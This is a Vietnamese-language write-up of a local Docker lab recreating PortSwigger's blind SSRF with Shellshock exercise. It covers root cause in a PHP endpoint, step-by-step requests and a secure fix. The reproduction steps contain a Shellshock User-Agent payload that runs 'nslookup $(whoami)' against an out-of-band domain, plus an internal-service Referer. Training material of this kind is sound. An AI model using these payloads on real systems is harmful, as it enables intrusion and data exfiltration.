# Blind SSRF kết hợp khai thác Shellshock

## 1. Nguồn gốc và mục tiêu

Lab local này mô phỏng [Blind SSRF with Shellshock exploitation](https://portswigger.net/web-security/ssrf/blind/lab-shellshock-exploitation) của PortSwigger Web Security Academy.

Mục tiêu là phát hiện tính năng analytics thực hiện request từ phía server tới URL nằm trong header `Referer`. Sau đó khai thác việc server chuyển tiếp `User-Agent` tới một service nội bộ có hành vi mô phỏng Shellshock để tạo callback out-of-band (OOB).

Local build dùng Docker service `lab-01-internal-shellshock` thay cho việc quét dải `192.168.0.X` của lab gốc. Internal target là emulator regex, không chạy Bash vulnerable thật, nhưng vẫn giữ nguyên data flow của bài.

Relevant files:

- [Vulnerable product endpoint](app/product.php)
- [Shellshock-style internal target](internal-shellshock/app/index.php)
- [OOB collector](oob-listener/app/collect.php)
- [OOB interaction viewer](oob-listener/app/interactions.php)
- [Evidence screenshots](evidence/)
- [Secure reference](secure-reference/product.php)

## 2. `interactions.php` dùng để làm gì?

Blind SSRF thường không trả response của internal server về browser. Vì vậy cần một observation channel riêng.

Trong local lab:

1. `collect.php` nhận callback từ internal target và ghi value/timestamp vào `/var/lib/oob/interactions.json`.
2. `interactions.php` đọc JSON và hiển thị các interaction đã ghi nhận.

Mở `http://localhost:8181/interactions.php` sau khi gửi payload là cách xem bằng chứng OOB. Endpoint này không thực hiện SSRF, không execute payload và không phải internal target.

Ví dụ:

```json
[
  {
    "value": "www-data.training.oob",
    "time": "2026-09-05T16:03:23+00:00"
  }
]
```

`www-data` là username của process trong internal container; `training.oob` là token do người chơi cung cấp.

### Vì sao không dùng Burp Collaborator?

Lab gốc dùng Burp Collaborator để nhận DNS/HTTP interaction. Bản local dùng collector riêng để chạy offline, không cần account hoặc dịch vụ bên ngoài và cho kết quả deterministic. Về chức năng, `interactions.php` tương đương màn hình interaction của Collaborator, còn `collect.php` là callback receiver; nó không tạo DNS Internet thật.

## 3. Build và khởi động lab

Mở PowerShell tại thư mục `SSRF`, nơi chứa `docker-compose.yml`:

```powershell
docker compose up --build -d
```

Truy cập:

```text
Shop:                 http://localhost:8101
OOB interaction view: http://localhost:8181/interactions.php
```

Dừng lab:

```powershell
docker compose down
```

## 4. Phân tích source và root cause

### 4.1. Untrusted input đi vào source nào?

Header HTTP do client gửi lên nên `Referer` và `User-Agent` đều là untrusted input. Trong [`app/product.php`](app/product.php#L11), code đọc chúng:

```php
$referer = trim($_SERVER['HTTP_REFERER'] ?? '');
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'WeLikeToShop/1.0';
```

Sau đó `$referer` được dùng làm URL đích:

```php
if ($referer !== '' && filter_var($referer, FILTER_VALIDATE_URL)) {
    ...
    @file_get_contents($referer, false, $context);
}
```

`FILTER_VALIDATE_URL` chỉ xác nhận syntax URL. Nó không cho biết host có an toàn, có thuộc internal network, loopback, Docker bridge hoặc metadata endpoint hay không.

### 4.2. SSRF sink là `file_get_contents()`

Sink trực tiếp:

```php
@file_get_contents($referer, false, $context);
```

Luồng source-to-sink:

```text
Source: $_SERVER['HTTP_REFERER']
        |
        v
Weak validation: FILTER_VALIDATE_URL
        |
        v
Sink: file_get_contents($referer, false, $context)
```

`file_get_contents()` không tự động là lỗi. Nó trở thành SSRF vì nhận URL hoàn toàn do client điều khiển và thực hiện request từ network namespace của public shop container. Server, không phải browser, trở thành HTTP client.

### 4.3. User-Agent tạo cầu nối tới internal service

Public server tạo request context như sau:

```php
$context = stream_context_create([
    'http' => [
        'method' => 'GET',
        'timeout' => 2,
        'ignore_errors' => true,
        'header' => "User-Agent: "
            . str_replace(["\r", "\n"], '', $userAgent)
            . "\r\n",
    ],
]);
```

Việc loại CR/LF chỉ ngăn header injection cơ bản; nội dung `User-Agent` vẫn do attacker chọn. Attacker vì vậy kiểm soát cả destination của SSRF lẫn dữ liệu được đưa vào header request nội bộ.

### 4.4. Downstream Shellshock-style target

[`internal-shellshock/app/index.php`](internal-shellshock/app/index.php) nhận `User-Agent`, kiểm tra function-definition prefix và OOB token rồi mô phỏng callback `www-data.<token>`. Nó không chạy Bash thật; đây là emulator an toàn để giữ data flow đào tạo.

### 4.5. Root cause chi tiết

Root cause gồm các lỗi liên kết:

1. `HTTP_REFERER` do client kiểm soát được dùng làm destination của server-side request.
2. `FILTER_VALIDATE_URL` kiểm tra syntax nhưng không bảo vệ network trust boundary.
3. `User-Agent` attacker-controlled được forward tới internal service.
4. Internal service có Shellshock-style behavior và tạo OOB callback.
5. Vì response internal không được phản hồi trực tiếp, attacker cần OOB channel để quan sát impact.

Nếu bỏ việc forward `User-Agent`, payload không tới downstream parser. Nếu bỏ OOB collector, request có thể vẫn xảy ra nhưng attacker không có bằng chứng trực tiếp.

### 4.6. Data flow

```mermaid
flowchart TD
    A["Attacker / Burp Repeater"] --> B["Referer URL and User-Agent"]
    B --> C["product.php reads HTTP_REFERER"]
    C --> D["FILTER_VALIDATE_URL only"]
    D --> E["file_get_contents(referer)"]
    B --> F["User-Agent copied to request context"]
    E --> G["Internal Shellshock-style service"]
    F --> G
    G --> H["Function prefix and OOB token recognized"]
    H --> I["Callback to collect.php"]
    I --> J["interactions.json"]
    J --> K["interactions.php displays evidence"]
```

## 5. Reproduce từng bước

### Step 1 — Xác nhận baseline

```http
GET /product.php?productId=1 HTTP/1.1
Host: localhost:8101
```

Product page hiển thị bình thường. Chưa có bằng chứng SSRF; ta mới xác định được endpoint hoạt động.

### Step 2 — Đặt URL vào `Referer`

Trong Burp Repeater, thêm:

```http
Referer: http://lab-01-internal-shellshock:8080/
```

Giữ `User-Agent` bình thường. Browser vẫn nhận product page bình thường vì response internal không được echo về client.

![Referer trỏ tới internal service](evidence/step-2-referer-forwarded.png)

URL này được dùng vì đó là Docker service name của internal target. Docker DNS cho phép public shop resolve tên này; browser bên ngoài không cần và không thể resolve nó. Đây là manh mối của blind SSRF.

### Step 3 — Kiểm tra User-Agent có được forward

```http
User-Agent: SSRF_TEST
```

Marker không có Shellshock syntax hoặc OOB token. Product page vẫn bình thường và chưa có interaction mới.

![User-Agent marker và internal Referer](evidence/step-3-user-agent-marker.png)

![Chưa có OOB interaction](evidence/step-3-oob-empty.png)

Điều này cho thấy primary response không phải observation channel, nhưng source code có một đường forward rõ ràng tới `HTTP_USER_AGENT` của internal target.

### Step 4 — Thử function prefix

```http
User-Agent: () { :; };
```

`()` và `{...}` tạo hình dạng function definition; `:` là no-op; `;` kết thúc definition. Prefix một mình chưa có command hoặc OOB token nên emulator không tạo callback.

### Step 5 — Thêm command nhưng chưa có OOB token

```http
User-Agent: () { :; }; /usr/bin/nslookup $(whoami)
```

`/usr/bin/nslookup` đại diện cho DNS lookup; `$(whoami)` đại diện cho command substitution lấy username process. Vì chưa có domain suffix nên chưa có OOB destination cụ thể. Không có interaction là kết quả mong đợi.

### Step 6 — Hoàn tất payload và quan sát OOB

```http
Referer: http://lab-01-internal-shellshock:8080/
User-Agent: () { :; }; /usr/bin/nslookup $(whoami).training.oob
```

Mở `http://localhost:8181/interactions.php`. Kết quả mong đợi:

```json
[
  {
    "value": "www-data.training.oob"
  }
]
```

![Request chứa final payload](evidence/step-6-final-request.png)

![OOB interaction được ghi nhận](evidence/step-6-oob-interaction.png)

Payload hoạt động theo thứ tự:

1. `Referer` khiến public shop gọi internal service.
2. Public shop forward `User-Agent`.
3. Function prefix match Shellshock-style pattern.
4. `nslookup` đại diện cho action tạo callback.
5. `$(whoami)` cung cấp username, được local emulator mô phỏng là `www-data`.
6. `.training.oob` là token nhận diện interaction.
7. Internal emulator gọi `collect.php`; endpoint này ghi JSON.
8. `interactions.php` đọc JSON và hiển thị bằng chứng.

Local emulator không execute Bash thật, `whoami` hoặc `nslookup` thật; nó chỉ nhận diện pattern và ghi equivalent value.

## 6. Code vulnerable và code an toàn

Vulnerable source là [`app/product.php`](app/product.php). Hai sink chính:

```php
// VULNERABLE: Referer attacker-controlled trở thành request target.
$referer = trim($_SERVER['HTTP_REFERER'] ?? '');
@file_get_contents($referer, false, $context);

// VULNERABLE: User-Agent tùy ý được forward tới internal target.
'header' => "User-Agent: " . $userAgent . "\r\n",
```

Safe reference là [`secure-reference/product.php`](secure-reference/product.php), chỉ dùng để đối chiếu và không được copy vào webroot vulnerable.

| Security concern | Code vulnerable | Code an toàn |
| --- | --- | --- |
| URL source | Fetch trực tiếp `HTTP_REFERER` | Không fetch URL do client gửi |
| Validation | Chỉ `FILTER_VALIDATE_URL` | Fixed destination và network policy |
| Header forwarding | Forward User-Agent tùy ý | Header được tạo từ giá trị trusted |
| Network boundary | Container reach internal services | Egress filtering và block private ranges |
| Downstream Shellshock | CGI tin header data | Patch hoặc bỏ Bash/CGI vulnerable |

### Code fix ưu tiên

Không dùng `Referer` làm analytics URL. Destination phải do server cấu hình:

```php
<?php
// SAFE: destination do server configuration quyết định.
$analyticsUrl = 'https://analytics.example.internal/collect';

$context = stream_context_create([
    'http' => [
        'method' => 'POST',
        'timeout' => 2,
        'ignore_errors' => true,
        'header' => "Content-Type: application/json\r\n",
        'content' => json_encode([
            'path' => $_SERVER['REQUEST_URI'] ?? '/',
        ], JSON_THROW_ON_ERROR),
    ],
]);

@file_get_contents($analyticsUrl, false, $context);
```

Nếu bắt buộc có dynamic URL, cần strict allowlist, canonicalization một lần, DNS resolution rồi IP validation, kiểm soát redirect, block private/loopback/link-local/metadata ranges, giới hạn port và egress firewall. Không forward attacker-controlled headers tới internal service.

## 7. Kết luận

Blind SSRF không cần trả response internal về browser. Nếu public server reach được internal service và có OOB channel, attacker vẫn chứng minh được request đã xảy ra và kích hoạt downstream behavior.

Root cause của lab là `Referer` do client kiểm soát được đưa vào `file_get_contents()`, sau đó `User-Agent` cũng được forward tới internal Shellshock-style service. `interactions.php` cung cấp bằng chứng local tương đương interaction view của Burp Collaborator trong lab gốc.
